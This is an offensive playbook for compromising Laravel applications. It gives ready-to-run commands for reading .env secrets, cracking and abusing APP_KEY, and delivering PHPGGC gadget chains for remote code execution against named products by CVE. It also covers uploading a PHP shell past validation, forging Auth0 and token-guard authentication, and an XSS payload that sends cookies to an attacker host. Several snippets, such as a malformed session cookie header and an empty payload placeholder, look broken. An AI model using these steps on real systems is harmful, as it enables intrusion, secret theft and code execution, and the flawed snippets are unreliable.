# Laravel Field Playbook

## Laravel Fingerprinting and Exposed Dev Endpoints

**When to use:** First contact with any PHP web target — determine whether the stack is Laravel and whether debug tooling is reachable before attacking application logic.

Actions:
1. Probe known dev endpoints unauthenticated. Any 200 or redirect-with-content is a finding.
2. Check response headers and cookies for framework fingerprints.
3. Run a templated scan if you have a scanner.

```bash
# Manual spot checks
for p in _ignition/health-check _debugbar telescope horizon; do curl -sk https://target/$p | head -n1; done
```

```bash
# Templated scan
nuclei -nt -u https://target -tags laravel -rl 30
```

| Signal | Meaning |
|---|---|
| `X-Powered-By: PHP/8.x` | PHP stack, no framework detail |
| `XSRF-TOKEN` cookie | Laravel session/CSRF stack |
| `laravel_session` cookie | Laravel session driver active |
| `/_ignition/health-check` 200 | Ignition debug tool present (used by CVE-2021-3129) |
| `/_debugbar` 200 | Debugbar enabled |
| `/telescope` 200 | Telescope dev monitor — broad disclosure |
| `/horizon` 200 | Horizon queue dashboard — version disclosure, CSRF-protected actions |
| Blade-styled error page | Laravel confirmed |

4. Record the Laravel version if disclosed (Horizon/Telescope banners, `composer.lock`, or debug pages).

## Unsafe Raw SQL Helpers

**When to use:** White-box review of a Laravel codebase, or when you can read PHP source through a debug page or disclosure bug.

Actions:
1. Grep for raw query helpers where user input reaches the SQL string rather than a bound parameter.
2. Treat every hit where the argument is built by concatenation or interpolation as injectable.
3. Confirm reachability: identify the route/parameter feeding the tainted fragment.

```bash
rg -n "whereRaw|selectRaw|orderByRaw|havingRaw|DB::raw|unprepared\(" -g"*.php" app/
```

| Pattern | Risk |
|---|---|
| `whereRaw("x = ".$req->input('x'))` | Direct injection |
| `orderByRaw($req->input('sort'))` | Injection via ORDER BY / subquery |
| `DB::raw("select ".$col)` | Identifier injection |
| `DB::select("... ".$id)` | Direct injection |
| `unprepared($sql)` | Raw statement, no binding |
| `whereRaw("x = ?", [$val])` | Safe — bound parameter |

4. Escalate a confirmed injection to the application's database context (read `.env` for `DB_*` credentials via the disclosure path below, or use the SQLi directly).

## APP_KEY Recovery

**When to use:** Before attempting any Laravel deserialization/decrypt exploit. The 32-byte `APP_KEY` unlocks every encrypted cookie, session, and signed value.

Preconditions: a file-disclosure bug, a debug error page, or any read of `.env`.

Actions:
1. Target the standard env file path directly and via traversal.

```bash
curl -sk https://target/../.env
curl -sk https://target/.env
```

2. Also probe common disclosure sinks if the direct path fails (vendor/phpunit exposure, backup archives).

```bash
for p in .env .env.backup .env.example storage/logs/laravel.log vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php; do
  code=$(curl -sk -o /dev/null -w '%{http_code}' "https://target/$p"); echo "$code $p";
done
```

3. Extract the key. Laravel stores it base64-encoded; keep the `base64:` prefix intact when passing to tooling.

```
APP_KEY=base64:c2VjcmV0a2V5dmFsdWVzZWNyZXRrZXl2YWx1ZXZhbHVlc2VjcmV0
```

4. Read `APP_DEBUG` from the same file — `true` unlocks the debug-surface techniques below.

## Decrypting Laravel Cookies and Tokens

**When to use:** You have the `APP_KEY` and want plaintext from a captured cookie, session token, or signed value.

Preconditions: `APP_KEY` (32 bytes, base64-prefixed), a captured ciphertext, `laravel_crypto_killer.py`, PHP 8.x.

Actions:
1. Decrypt a cookie or token.

```bash
./laravel_crypto_killer.py decrypt -k "base64:$APP_KEY" -v "$CIPHERTEXT"
```

2. Confirm the payload shape: base64 of a JSON object with `iv`, `value`, `mac`, and `tag` (GCM only).

```
{
"iv" : "Base64(random 16-byte IV)",
"value": "Base64(ciphertext)",
"mac" : "HMAC_SHA256(iv||value, APP_KEY)",
"tag" : "" // only used for AEAD ciphers (GCM)
}
```

3. Note the serialization switch: `encrypt($value, $serialize=true)` serializes the plaintext by default; `decrypt($payload, $unserialize=true)` unserializes it. Any decrypt sink reachable with a forged payload is a PHP object-injection path to RCE via `__wakeup` / `__destruct`.

## Forging Encrypted Payloads (Gadget Chain to RCE)

**When to use:** You hold the `APP_KEY` and have identified a `decrypt()` sink (route param, cookie, session).

Preconditions: `APP_KEY`; PHPGGC; `laravel_crypto_killer.py`; a reachable decrypt sink.

Actions:
1. Build a gadget chain and encrypt it with the recovered key.

```bash
# Encrypt a phpggc chain with a known APP_KEY
laravel_crypto_killer.py encrypt -k "base64:$APP_KEY" -v "$(phpggc Laravel/RCE13 system id -b -f)"
```

2. Alternative in-app forging when you can execute code on the host (e.g. `php artisan tinker`):

```php
use Illuminate\Support\Facades\Crypt;

$chain = base64_decode(' '); // e.g. phpggc Laravel/RCE13 system id -b -f
$evil = Crypt::encrypt($chain); // JSON->Base64 cipher ready to paste
```

3. Deliver the ciphertext to the sink.

```bash
# Invoice Ninja ≤5 – /route/{hash}
php8.2 phpggc Laravel/RCE13 system id -b -f | \
./laravel_crypto_killer.py encrypt -k "base64:$APP_KEY" -v - | \
xargs -I% curl "https://victim/route/%"

# Snipe-IT ≤6 – XSRF-TOKEN cookie
php7.4 phpggc Laravel/RCE9 system id -b | \
./laravel_crypto_killer.py encrypt -k "base64:$APP_KEY" -v - > xsrf.txt
curl -H "Cookie: XSRF-TOKEN=$(cat xsrf.txt)" https://victim/login

# Crater – cookie-based session
php8.2 phpggc Laravel/RCE15 system id -b > payload.bin
./laravel_crypto_killer.py encrypt -k "base64:$APP_KEY" -v payload.bin --session_cookie= > forged.txt
curl -H "Cookie: laravel_session= ; =$(cat forged.txt)" https://victim/login
```

| Sink type | Where to place the forgery | Chain to try first |
|---|---|---|
| Route parameter | Path segment (`/route/<cipher>`) | `Laravel/RCE13` |
| XSRF-TOKEN cookie | `Cookie: XSRF-TOKEN=<cipher>` (needs `Passport::withCookieSerialization()`) | `Laravel/RCE9` |
| Cookie session driver | `Cookie: laravel_session=<cipher>` (`SESSION_DRIVER=cookie`) | `Laravel/RCE15` |

4. Verify RCE separately from deserialization: the request returning a delay/output difference is the success signal.

## Known Vulnerable Decrypt Sinks

**When to use:** You need a concrete target application and version rather than a generic app.

| Project | Affected versions | Sink | Gadget chain |
|---|---|---|---|
| Invoice Ninja | ≤ v5 (CVE-2024-55555) | `/route/{hash}` → `decrypt($hash)` | `Laravel/RCE13` |
| Snipe-IT | ≤ v6 (CVE-2024-48987) | `XSRF-TOKEN` cookie (requires `Passport::withCookieSerialization()`) | `Laravel/RCE9` |
| Crater | CVE-2024-55556 | `laravel_session` cookie (`SESSION_DRIVER=cookie`) | `Laravel/RCE15` |

Actions:
1. Identify the product by UI, headers, or route shape (`/route/`, `/login`).
2. Confirm the version.
3. Retrieve the `APP_KEY`.
4. Encrypt and deliver per the table above.

## Offline APP_KEY Brute-Force

**When to use:** You have one or more captured encrypted cookies and want to recover the `APP_KEY` offline — no application interaction required.

Preconditions: Python `Crypto`/`pycryptodome`; a wordlist of candidate keys; captured ciphertext.

Actions:
1. Crack a single token against a key list.

```bash
./laravel_crypto_killer.py bruteforce -v "$CIPHERTEXT" -kf appkeys.txt
```

2. Expect a low per-token hit rate but a large aggregate yield against internet-wide corpora (historically ~3.5–4% of sampled tokens cracked).
3. Reuse any cracked key against every other ciphertext from the same host — key reuse across tenants is common.

| Candidate source | Notes |
|---|---|
| `composer.lock` / `.env` in a leaked repo or backup | Direct hit |
| Hard-coded template defaults (UltimatePOS, Invoice Ninja, XPanel) | Top-10 keys cover a large share of real deployments |
| Password/key wordlists with `base64:` prefix added | Test raw 32-byte and base64 forms |

4. For bulk corpora (Shodan/Censys dumps), use a high-throughput AES-CBC/GCM cracker (e.g. `nounours`) — on GPU clusters it reaches roughly 1.5 billion attempts/second, enough for full-dataset sweeps in minutes.

## CVE-2024-52301 — argv/env Override to Auth Bypass

**When to use:** Target runs a Laravel version that parses PHP `argv` on HTTP requests, and you want to flip the app environment per request (often to reach a debug or bypass branch).

Preconditions: PHP `register_argc_argv=On` (default on many distros) **and** a Laravel version that reads `argv` for HTTP requests. Not patched in versions that ignore argv on HTTP.

Actions:
1. Confirm the override works.

```bash
curl -sk "https://target/?--env=local" | head -n 40
```

Look for environment-dependent changes: debug banners, verbose errors, different footers, reflected string.

2. If the app branches on `app()->environment('preprod')` (or similar trusted env names), send the login POST with the override appended.

```
POST /login?--env=preprod HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

email=a@b.c&password=whatever&remember=0xdf
```

3. Confirm the bypass by accessing a protected route with the resulting session cookie.

| Note | Detail |
|---|---|
| Scope | Per-request only; nothing persists server-side |
| Requirement | `register_argc_argv=On` + vulnerable Laravel build |
| Side benefit | Surfaces verbose errors and environment-gated code paths |

4. Mitigations to report: disable `register_argc_argv` for PHP-FPM/Apache; upgrade Laravel to ignore argv on HTTP; remove production trust assumptions tied to `app()->environment()`.

## CVE-2025-27515 — Wildcard File Validation Bypass (`files.*`)

**When to use:** Target runs an affected Laravel version and accepts wildcard file uploads; you want to land an unvalidated file into a web-accessible disk.

Preconditions: Laravel 10.0–10.48.28, 11.0.0–11.44.0, or 12.0.0–12.1.0 **and** an upload endpoint whose `FormRequest::rules()` uses `files.*` / `images.*`.

Actions:
1. Find candidate endpoints.

```bash
rg -n "files\.\*|images\.\*" -g"*.php" app/
```

2. In pre-production, hook `Illuminate\Validation\Validator::validate()` via Xdebug or Laravel Telescope to log requests hitting the vulnerable rule.
3. Capture a legitimate upload in Burp Repeater.
4. Replay with the same part duplicated under a crafted field name containing placeholder tokens, so the wildcard expansion is confused and the second part skips validation but still hydrates an `UploadedFile`.

```bash
curl -sk https://target/upload \
-F 'files[0]=@ok.png;type=image/png' \
-F 'files[0][__asterisk__payload]=@shell.php;type=text/plain' \
-F 'description=lorem'
```

5. Fuzz key shapes until one bypasses validation but is still written to disk.

```
files.__dot__0
files[0][0]
files[0][uuid]
files[0][alt][0]
files[0][__asterisk__payload]
```

6. Confirm storage location and access. `php artisan storage:link` typically exposes `storage/app/public` under `public/` — verify the forged file is reachable over HTTP and executes (e.g. `shell.php` with a `.php` extension on a PHP-handled path).

7. Patched versions reject crafted attribute names immediately — a rejection is the negative result.

## CVE-2025-47275 — Auth0 CookieStore Tag Brute-Force

**When to use:** The app uses Auth0 login with the default CookieStore backend and a vulnerable `auth0/auth0-php`.

Preconditions: `auth0/auth0-php < 8.14.0` **and** `.env` contains `AUTH0_SESSION_STORAGE=cookie`.

Actions:
1. Confirm preconditions.

```bash
rg -n "auth0/auth0-php" composer.lock
rg -n "AUTH0_SESSION_STORAGE" .env
```

2. Capture the Auth0 session cookie.
3. Modify the JSON payload inside the cookie — set `"sub":"auth0|admin"` and elevate `app_metadata.roles` — keeping the original `iv`/`value`/`mac` fields.
4. Brute-force the short GCM tag offline.
5. Replay the modified cookie to obtain a valid Laravel guard session.

## CVE-2025-48490 — lomkit/laravel-rest-api Validation Override

**When to use:** The app uses `lomkit/laravel-rest-api` and you can craft update payloads to skip validation.

Preconditions: `lomkit/laravel-rest-api < 2.13.0`.

Actions:
1. Confirm the dependency version.

```bash
rg -n "lomkit/laravel-rest-api" composer.lock
```

2. Send an update action with a crafted field that overwrites the earlier rule for the same attribute (e.g. a filter field supplied during an update).
3. Assess impact: mass assignment of protected attributes, or unvalidated filter criteria reaching SQL.

## Token Guard: Non-String API Credentials

**When to use:** Target exposes an API route using Laravel's built-in token guard (`driver => token`, commonly `auth:api`) and you suspect type-coercion bypass.

Preconditions: `config/auth.php` shows the token driver with `hash => false`, a plain-text `api_token` column on MySQL/MariaDB, and a Laravel version before the fix (vendor patched token type validation in 12.68.0 and 13.29.0). Not applicable to Sanctum or Passport.

Actions:
1. White-box confirm the driver, hash setting, user provider, database engine, and framework version.

```bash
rg -n "'driver'|'hash'|'provider'" config/auth.php
rg -n "laravel/framework" composer.lock
```

2. Send a JSON array where a string token is expected. The array reaches the user provider as a `whereIn` value; numeric coercion can match an existing nonnumeric token.

```bash
curl -i 'https://target/api/user' -H 'Accept: application/json' \
-H 'Content-Type: application/json' -d '{"api_token":[0]}'
```

3. Use the route's allowed method — the example above is a POST because of `-d`; a GET-only endpoint needs an equivalent GET request.
4. Validate the result against a control: a 200 on a public route is not a finding. Use a harmless authenticated read endpoint and compare with a missing/incorrect string token and with the array payload.

| Test | Expected if vulnerable |
|---|---|
| `api_token` missing | 401 |
| `api_token` = random string | 401 |
| `api_token` = `[0]` (JSON, integer element) | 200 as another user |

5. Note: a query string such as `api_token[]=0` supplies **string** elements and is not equivalent to the JSON integer array payload.

## Signed URL vs Body Input

**When to use:** Target uses Laravel signed URLs and you want to change a signed value without invalidating the signature.

Preconditions: A valid signed link (path + query string signed). The signature does not cover the body.

Actions:
1. Obtain a valid signed link.
2. Replay it with an innocuous replacement for a signed query value in the request body.

```
GET /unsubscribe?email=alice%40example.test&signature=VALID_SIGNATURE HTTP/1.1
Content-Type: application/json

{"email":"bob@example.test"}
```

3. Check whether the action operates on the body value while signature validation still passes. Also test a GET request carrying a JSON body.
4. White-box trace the signed field: confirm the controller reads `$request->query()` for signed values, and inspect any `hasValidSignatureWhileIgnoring()` parameters the action treats as trusted.

| Observation | Conclusion |
|---|---|
| Signature rejected after body change | Not vulnerable — signature covers what you changed |
| Controller uses `$request->query()` for the signed field | Not vulnerable for that field |
| Body value drives account/resource selection, signature valid | Authorization finding |

## Debug Mode Information Disclosure

**When to use:** `APP_DEBUG=true` (or debug forced via the env-override technique above) — error pages expose source, config, and secrets, and are the usual prerequisite for other Laravel RCE chains.

Actions:
1. Confirm debug mode is on by triggering an error.

```bash
curl -sk https://target/does-not-exist-123 | head -n 60
```

2. Look for the Ignition debug page, environment values, `APP_KEY`, database credentials, and stack traces with file contents.
3. Known exposure example: `http://127.0.0.1:8000/profiles` (dev server only).
4. Harvest `APP_KEY` and `APP_DEBUG` from the disclosure and continue with the forging workflow above.

## CVE-2024-13918 / CVE-2024-13919 — Reflected XSS in Whoops Debug Pages

**When to use:** Laravel 11.9.0–11.35.1 with `APP_DEBUG=true` (globally, or forced by a misconfigured env override such as CVE-2024-52301).

Preconditions: affected version range and debug mode enabled.

Actions:
1. Trigger an uncaught exception with a reflected payload. Whoops echoes request/route content without HTML encoding.

```bash
curl -sk "https://target/boom/%3Cscript%3Efetch('//attacker/x?c='+document.cookie)%3C/script%3E"
```

2. Confirm the payload is reflected unencoded in the error page.

Minimal reproducer to plant in the target app:

```php
// blade/web.php (attacker-controlled param reflected)
Route::get('/boom/{id}', function ($id) {
abort(500);
});
```

3. Exploit impact: steal `XSRF-TOKEN`, leak stack traces containing secrets, use a browser-based pivot to reach `_ignition/execute-solution` in victim sessions, or chain with passwordless dashboards relying on cookies.
4. If debug is normally off, look for staging hosts via forced errors in background jobs/queue workers and probe the `_ignition/health-check` endpoint.

## laravel-crypto-killer Reference Usage

**When to use:** You need the exact invocation for encrypt/decrypt/brute-force against CBC and GCM payloads; the tool transparently regenerates the HMAC/tag field.

Actions:
1. Encrypt a phpggc chain with a known `APP_KEY`.

```bash
laravel_crypto_killer.py encrypt -k "base64:$APP_KEY" -v "$(phpggc Laravel/RCE13 system id -b -f)"
```

2. Decrypt a captured cookie or token.

```bash
laravel_crypto_killer.py decrypt -k "base64:$APP_KEY" -v "$CIPHERTEXT"
```

3. Brute-force keys against a token offline.

```bash
laravel_crypto_killer.py bruteforce -v "$CIPHERTEXT" -kf appkeys.txt
```

| Mode | Required arguments | Output |
|---|---|---|
| `encrypt` | `-k <key>`, `-v <plaintext>` (or `-` for stdin) | Base64 JSON payload, ready to paste |
| `encrypt` (session) | `--session_cookie=` | Cookie-format output with the `laravel_session` name |
| `decrypt` | `-k <key>`, `-v <ciphertext>` | Plaintext / unserialized object |
| `bruteforce` | `-v <ciphertext>`, `-kf <keyfile>` | Matching key, if any |
